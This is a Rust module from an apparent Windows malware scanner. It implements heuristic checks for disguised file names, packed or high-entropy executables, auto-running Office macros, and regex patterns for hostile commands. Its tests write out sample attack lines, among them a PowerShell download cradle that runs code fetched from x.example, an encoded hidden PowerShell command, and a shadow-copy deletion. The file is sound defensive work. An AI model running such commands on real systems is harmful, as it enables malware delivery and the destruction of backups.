//! Heuristic checks: signs that a file is *probably* malicious, without a
//! known signature. Every heuristic result is `Suspicious` at most, so it is
//! never quarantined automatically.

use crate::model::Severity;
use crate::paths;
use crate::signature::SignatureStatus;
use regex::RegexSet;
use std::io::{Cursor, Read};
use std::path::Path;
use std::sync::LazyLock;

/// One heuristic that fired.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Hit {
    pub severity: Severity,
    /// Short machine-friendly id, e.g. `double-extension`.
    pub check: &'static str,
    /// Human-readable explanation.
    pub detail: String,
}

fn hit(check: &'static str, detail: impl Into<String>) -> Hit {
    Hit {
        severity: Severity::Suspicious,
        check,
        detail: detail.into(),
    }
}

/// Why a file is being looked at. Some checks only make sense when the file
/// actually runs (from a startup entry or as a live process).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Origin {
    File,
    Running,
    Startup,
}

const EXECUTABLE_EXTS: &[&str] = &[
    "exe", "scr", "com", "pif", "cpl", "msi", "bat", "cmd", "js", "jse", "vbs", "vbe", "wsf", "hta", "ps1", "lnk",
    "dll",
];
const DECOY_EXTS: &[&str] = &[
    "pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx", "txt", "rtf", "jpg", "jpeg", "png", "gif", "mp3", "mp4", "avi",
    "zip", "rar", "csv", "html",
];
const SCRIPT_EXTS: &[&str] = &["ps1", "psm1", "vbs", "vbe", "js", "jse", "wsf", "hta", "bat", "cmd"];
const OFFICE_ZIP_EXTS: &[&str] = &[
    "docm", "xlsm", "pptm", "dotm", "xltm", "xlam", "ppam", "docx", "xlsx", "pptx",
];
const OFFICE_OLE_EXTS: &[&str] = &["doc", "xls", "ppt", "dot", "xlt"];

fn ext_of(path: &Path) -> String {
    path.extension()
        .map(|e| e.to_string_lossy().to_ascii_lowercase())
        .unwrap_or_default()
}

/// Files worth deep-scanning: executables, scripts, Office documents and
/// anything that starts with an executable header.
pub fn is_interesting(path: &Path, head: &[u8]) -> bool {
    let ext = ext_of(path);
    head.starts_with(b"MZ")
        || EXECUTABLE_EXTS.contains(&ext.as_str())
        || SCRIPT_EXTS.contains(&ext.as_str())
        || OFFICE_ZIP_EXTS.contains(&ext.as_str())
        || OFFICE_OLE_EXTS.contains(&ext.as_str())
        || matches!(
            ext.as_str(),
            "sys" | "jar" | "iso" | "img" | "one" | "chm" | "reg" | "xll" | "wll"
        )
}

/// Run all heuristics on a file whose contents are in `data`.
pub fn analyze(path: &Path, data: &[u8], sig: &SignatureStatus, origin: Origin) -> Vec<Hit> {
    let mut hits = Vec::new();
    let ext = ext_of(path);

    if let Some(h) = check_file_name(path) {
        hits.push(h);
    }

    if data.starts_with(b"MZ") {
        hits.extend(check_pe(path, data, sig, origin));
    }

    if SCRIPT_EXTS.contains(&ext.as_str()) {
        if let Ok(text) = std::str::from_utf8(data)
            .map(str::to_owned)
            .or_else(|_| decode_utf16(data).ok_or(()))
        {
            hits.extend(analyze_command(&text).into_iter().map(|mut h| {
                h.check = "script";
                h
            }));
        }
    }

    if OFFICE_ZIP_EXTS.contains(&ext.as_str()) && data.starts_with(b"PK") {
        if let Some(vba) = extract_ooxml_vba(data) {
            hits.extend(check_macros(&vba));
        }
    } else if data.starts_with(&[0xD0, 0xCF, 0x11, 0xE0]) {
        hits.extend(check_macros(data));
    }
    hits
}

/// Fake extensions (`invoice.pdf.exe`), padding before the real extension, and
/// the right-to-left override character that visually reverses file names.
pub fn check_file_name(path: &Path) -> Option<Hit> {
    let name = path.file_name()?.to_string_lossy().to_string();
    if name.contains('\u{202E}') {
        return Some(hit(
            "rtlo-filename",
            "File name uses a hidden character to disguise its real extension",
        ));
    }
    let lower = name.to_ascii_lowercase();
    let parts: Vec<&str> = lower.split('.').collect();
    if parts.len() >= 3 {
        let last = parts[parts.len() - 1];
        let prev = parts[parts.len() - 2].trim();
        if EXECUTABLE_EXTS.contains(&last) && DECOY_EXTS.contains(&prev) && last != "lnk" {
            return Some(hit(
                "double-extension",
                format!("Looks like a .{prev} file but is actually a .{last} program"),
            ));
        }
    }
    if let Some(stem) = lower.rsplit_once('.').map(|(s, _)| s) {
        if stem.ends_with("     ") && EXECUTABLE_EXTS.contains(&ext_of(path).as_str()) {
            return Some(hit("padded-extension", "File name hides its extension behind spaces"));
        }
    }
    None
}

/// Shannon entropy in bits per byte (0 = constant, 8 = random/encrypted).
pub fn entropy(data: &[u8]) -> f64 {
    if data.is_empty() {
        return 0.0;
    }
    let mut counts = [0u64; 256];
    for &b in data {
        counts[b as usize] += 1;
    }
    let len = data.len() as f64;
    counts
        .iter()
        .filter(|&&c| c > 0)
        .map(|&c| {
            let p = c as f64 / len;
            -p * p.log2()
        })
        .sum()
}

const PACKER_SECTIONS: &[(&str, &str)] = &[
    ("upx0", "UPX"),
    ("upx1", "UPX"),
    (".aspack", "ASPack"),
    (".adata", "ASPack"),
    (".themida", "Themida"),
    (".winlice", "WinLicense"),
    (".vmp0", "VMProtect"),
    (".vmp1", "VMProtect"),
    (".mpress1", "MPRESS"),
    (".petite", "Petite"),
    (".enigma1", "Enigma"),
    (".nsp0", "NsPack"),
];

fn check_pe(path: &Path, data: &[u8], sig: &SignatureStatus, origin: Origin) -> Vec<Hit> {
    let mut hits = Vec::new();
    let Ok(pe) = goblin::pe::PE::parse(data) else {
        return hits;
    };
    let signed = sig.is_signed();

    if let SignatureStatus::Invalid { reason } = sig {
        hits.push(hit(
            "invalid-signature",
            format!("Program has a broken digital signature: {reason}"),
        ));
    }

    if !signed {
        // Known packer section names.
        for section in &pe.sections {
            let name = String::from_utf8_lossy(&section.name)
                .trim_end_matches('\0')
                .to_ascii_lowercase();
            if let Some((_, packer)) = PACKER_SECTIONS.iter().find(|(s, _)| *s == name) {
                hits.push(hit(
                    "packed",
                    format!("Unsigned program packed with {packer}, often used to hide malware"),
                ));
                break;
            }
        }
        // Encrypted / compressed code: executable sections with near-random bytes.
        if !hits.iter().any(|h| h.check == "packed") {
            const IMAGE_SCN_MEM_EXECUTE: u32 = 0x2000_0000;
            for section in &pe.sections {
                if section.characteristics & IMAGE_SCN_MEM_EXECUTE == 0 {
                    continue;
                }
                let start = section.pointer_to_raw_data as usize;
                let end = start.saturating_add(section.size_of_raw_data as usize).min(data.len());
                if end <= start || end - start < 4096 {
                    continue;
                }
                let e = entropy(&data[start..end]);
                if e > 7.2 {
                    hits.push(hit(
                        "high-entropy",
                        format!("Unsigned program's code looks encrypted or compressed (entropy {e:.2} of 8)"),
                    ));
                    break;
                }
            }
        }
        // Unsigned code that actually runs from a folder programs rarely live in.
        let lower = path.to_string_lossy().to_ascii_lowercase();
        if origin != Origin::File
            && paths::is_risky_location(path)
            && !lower.contains("\\downloads\\")
            && !paths::is_known_tool_location(path)
        {
            let how = if origin == Origin::Startup {
                "starts with Windows"
            } else {
                "is running"
            };
            hits.push(hit(
                "unsigned-risky-location",
                format!("Unsigned program {how} from a temporary or app-data folder"),
            ));
        }
    }
    hits
}

static COMMAND_PATTERNS: LazyLock<(RegexSet, Vec<&'static str>)> = LazyLock::new(|| {
    let rules: Vec<(&str, &str)> = vec![
        (
            r"(?i)powershell(\.exe)?\b.*\s-(e|ec|enc|encodedcommand)\s+[A-Za-z0-9+/=]{40,}",
            "Runs a hidden, encoded PowerShell command",
        ),
        (
            r"(?i)(downloadstring|downloadfile|invoke-webrequest|\biwr\b|net\.webclient|start-bitstransfer).*(iex|invoke-expression|start-process|\.invoke\()",
            "Downloads code from the internet and runs it",
        ),
        (
            r"(?i)frombase64string.*(iex|invoke-expression|\[reflection\.assembly\]::load)",
            "Decodes hidden code and runs it",
        ),
        (
            r"(?i)(-w|-windowstyle)\s+(hidden|1)\b.*(http|downloadstring|-enc)",
            "Runs PowerShell in a hidden window to fetch code",
        ),
        (
            r"(?i)add-mppreference\s+.*-exclusion(path|process|extension)",
            "Adds an exclusion to Windows Defender",
        ),
        (
            r"(?i)set-mppreference\s+.*-disable(realtimemonitoring|behaviormonitoring|ioavprotection)",
            "Turns off Windows Defender protection",
        ),
        (
            r"(?i)vssadmin(\.exe)?\s+delete\s+shadows",
            "Deletes backup snapshots (common in ransomware)",
        ),
        (
            r"(?i)wmic(\.exe)?\s+shadowcopy\s+delete",
            "Deletes backup snapshots (common in ransomware)",
        ),
        (
            r"(?i)bcdedit(\.exe)?\s+.*recoveryenabled\s+no",
            "Disables Windows recovery (common in ransomware)",
        ),
        (
            r"(?i)certutil(\.exe)?\s+.*-urlcache.*https?://",
            "Uses certutil to download a file",
        ),
        (
            r"(?i)bitsadmin(\.exe)?\s+.*/transfer.*https?://",
            "Uses bitsadmin to download a file",
        ),
        (
            r"(?i)mshta(\.exe)?\s+.*(https?://|javascript:|vbscript:)",
            "Uses mshta to run remote or inline script",
        ),
        (
            r"(?i)regsvr32(\.exe)?\s+.*/i:\s*https?://",
            "Uses regsvr32 to run a remote script",
        ),
        (
            r"(?i)rundll32(\.exe)?\s+.*(javascript:|\\appdata\\|\\temp\\|\\users\\public\\)",
            "Uses rundll32 to run code from an unusual place",
        ),
        (
            r#"(?i)createobject\(\s*["']wscript\.shell["']\s*\).*\.run"#,
            "Script launches other programs",
        ),
        (r"(?i)urldownloadtofile", "Downloads a file from the internet"),
    ];
    let set = RegexSet::new(rules.iter().map(|(p, _)| *p)).expect("valid regexes");
    (set, rules.into_iter().map(|(_, d)| d).collect())
});

/// Look for attack patterns in a command line or script text.
pub fn analyze_command(text: &str) -> Vec<Hit> {
    // Collapse line breaks so multi-line scripts match patterns spanning lines
    // (capped to keep regex work bounded on huge files).
    let flat: String = text
        .chars()
        .take(2_000_000)
        .map(|c| if c == '\n' || c == '\r' { ' ' } else { c })
        .collect();
    let (set, descriptions) = &*COMMAND_PATTERNS;
    set.matches(&flat)
        .into_iter()
        .map(|i| hit("command", descriptions[i]))
        .collect()
}

fn decode_utf16(data: &[u8]) -> Option<String> {
    let body = data.strip_prefix(&[0xFF, 0xFE])?;
    let units: Vec<u16> = body.as_chunks::<2>().0.iter().map(|c| u16::from_le_bytes(*c)).collect();
    Some(String::from_utf16_lossy(&units))
}

/// Pull `vbaProject.bin` out of a modern (zip-based) Office document.
fn extract_ooxml_vba(data: &[u8]) -> Option<Vec<u8>> {
    let mut zip = zip::ZipArchive::new(Cursor::new(data)).ok()?;
    let name = zip
        .file_names()
        .find(|n| n.to_ascii_lowercase().ends_with("vbaproject.bin"))?
        .to_string();
    let mut file = zip.by_name(&name).ok()?;
    if file.size() > 50 * 1024 * 1024 {
        return None;
    }
    let mut out = Vec::new();
    file.read_to_end(&mut out).ok()?;
    Some(out)
}

const AUTO_EXEC: &[&str] = &[
    "autoopen",
    "auto_open",
    "document_open",
    "workbook_open",
    "autoexec",
    "autoclose",
    "document_close",
    "auto_close",
    "workbook_activate",
    "document_contentcontrolonenter",
];
const MACRO_DANGER: &[(&str, &str)] = &[
    ("shell", "runs programs"),
    ("wscript.shell", "runs programs"),
    ("powershell", "launches PowerShell"),
    ("urldownloadtofile", "downloads files"),
    ("xmlhttp", "connects to the internet"),
    ("winhttp", "connects to the internet"),
    ("adodb.stream", "writes files to disk"),
    ("createprocess", "runs programs"),
    ("virtualalloc", "injects code into memory"),
    ("rtlmovememory", "injects code into memory"),
];

/// Inspect the VBA macros in an OLE container (an old-style `.doc`/`.xls`, or
/// a `vbaProject.bin` from a modern document).
fn check_macros(ole: &[u8]) -> Vec<Hit> {
    let source = decompress_vba_modules(ole).to_ascii_lowercase();
    if source.is_empty() {
        return Vec::new();
    }
    let auto = AUTO_EXEC.iter().find(|a| source.contains(*a));
    let mut dangers: Vec<&str> = MACRO_DANGER
        .iter()
        .filter(|(k, _)| source.contains(k))
        .map(|(_, d)| *d)
        .collect();
    dangers.dedup();
    match (auto, dangers.is_empty()) {
        (Some(a), false) => vec![hit(
            "office-macro",
            format!(
                "Office macro runs automatically when opened ({a}) and {}",
                dangers.join(", ")
            ),
        )],
        (Some(a), true) => vec![hit(
            "office-macro",
            format!("Office macro runs automatically when opened ({a})"),
        )],
        _ => Vec::new(),
    }
}

/// Find and decompress VBA source modules inside an OLE file.
///
/// VBA source is stored with MS-OVBA compression. Rather than fully parse the
/// OLE directory, this tries every compressed-container signature and keeps
/// results that look like VBA source (they start with `Attribute VB_`).
pub fn decompress_vba_modules(data: &[u8]) -> String {
    let mut out = String::new();
    let mut i = 0;
    while i + 3 < data.len() {
        if data[i] == 0x01 {
            let header = u16::from_le_bytes([data[i + 1], data[i + 2]]);
            if header & 0x7000 == 0x3000 {
                if let Some(text) = ovba_decompress(&data[i..]) {
                    if text.starts_with(b"Attribute VB_") || text.starts_with(b"Attribute\x20VB_") {
                        out.push_str(&String::from_utf8_lossy(&text));
                        out.push('\n');
                    }
                }
            }
        }
        i += 1;
    }
    out
}

/// MS-OVBA decompression (section 2.4.1).
fn ovba_decompress(data: &[u8]) -> Option<Vec<u8>> {
    if data.first() != Some(&0x01) {
        return None;
    }
    let mut out: Vec<u8> = Vec::new();
    let mut pos = 1;
    // Decompress up to 64 chunks (each holds at most 4096 bytes).
    for _ in 0..64 {
        if pos + 2 > data.len() {
            break;
        }
        let header = u16::from_le_bytes([data[pos], data[pos + 1]]);
        if header & 0x7000 != 0x3000 {
            break;
        }
        let chunk_size = (header & 0x0FFF) as usize + 3;
        let compressed = header & 0x8000 != 0;
        let chunk_end = (pos + chunk_size).min(data.len());
        let chunk_start_out = out.len();
        let mut p = pos + 2;
        if !compressed {
            out.extend_from_slice(data.get(p..p + 4096)?);
        } else {
            while p < chunk_end {
                let flags = data[p];
                p += 1;
                for bit in 0..8 {
                    if p >= chunk_end {
                        break;
                    }
                    if flags & (1 << bit) == 0 {
                        out.push(data[p]);
                        p += 1;
                    } else {
                        if p + 2 > chunk_end {
                            return None;
                        }
                        let token = u16::from_le_bytes([data[p], data[p + 1]]);
                        p += 2;
                        let decompressed = out.len() - chunk_start_out;
                        let bit_count = (usize::BITS - (decompressed.max(1) - 1).leading_zeros()).max(4) as u16;
                        let length_mask = 0xFFFFu16 >> bit_count;
                        let offset_mask = !length_mask;
                        let length = (token & length_mask) as usize + 3;
                        let offset = ((token & offset_mask) >> (16 - bit_count)) as usize + 1;
                        if offset > decompressed {
                            return None;
                        }
                        let src = out.len() - offset;
                        for k in 0..length {
                            out.push(out[src + k]);
                        }
                    }
                }
            }
        }
        pos += chunk_size;
        if out.len() > 4 * 1024 * 1024 {
            break;
        }
    }
    (!out.is_empty()).then_some(out)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn detects_double_extension() {
        let h = check_file_name(Path::new("invoice.pdf.exe")).unwrap();
        assert_eq!(h.check, "double-extension");
        assert!(check_file_name(Path::new("setup.exe")).is_none());
        assert!(check_file_name(Path::new("my.backup.zip")).is_none());
        assert!(check_file_name(Path::new("report\u{202E}fdp.exe")).is_some());
    }

    #[test]
    fn entropy_bounds() {
        assert_eq!(entropy(&[0u8; 1000]), 0.0);
        let all: Vec<u8> = (0..=255u8).cycle().take(256 * 16).collect();
        assert!((entropy(&all) - 8.0).abs() < 1e-9);
    }

    #[test]
    fn detects_download_cradle() {
        let hits =
            analyze_command("$c = New-Object Net.WebClient\n$s = $c.DownloadString('http://x.example/a.ps1')\nIEX $s");
        assert!(hits.iter().any(|h| h.detail.contains("Downloads code")));
        assert!(analyze_command("Get-ChildItem C:\\ | Sort-Object Length").is_empty());
    }

    #[test]
    fn detects_encoded_powershell() {
        let cmd = "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA";
        let hits = analyze_command(cmd);
        assert!(hits.iter().any(|h| h.detail.contains("encoded")));
    }

    #[test]
    fn detects_ransomware_commands() {
        assert!(!analyze_command("vssadmin.exe delete shadows /all /quiet").is_empty());
    }

    #[test]
    fn ovba_decompresses_uncompressed_literal_run() {
        // A compressed container with one compressed chunk holding literals only.
        let text = b"Attribute VB_Name = \"M\"\r\nSub AutoOpen()\r\nShell \"calc\"\r\nEnd Sub\r\n";
        let mut chunk = Vec::new();
        for group in text.chunks(8) {
            chunk.push(0u8); // all literals
            chunk.extend_from_slice(group);
        }
        let header: u16 = 0x8000 | 0x3000 | ((chunk.len() + 2 - 3) as u16);
        let mut data = vec![0x01];
        data.extend_from_slice(&header.to_le_bytes());
        data.extend_from_slice(&chunk);
        let out = ovba_decompress(&data).unwrap();
        assert_eq!(out, text);
        let hits = check_macros(&data);
        assert_eq!(hits.len(), 1);
        assert!(hits[0].detail.contains("autoopen"));
    }
}
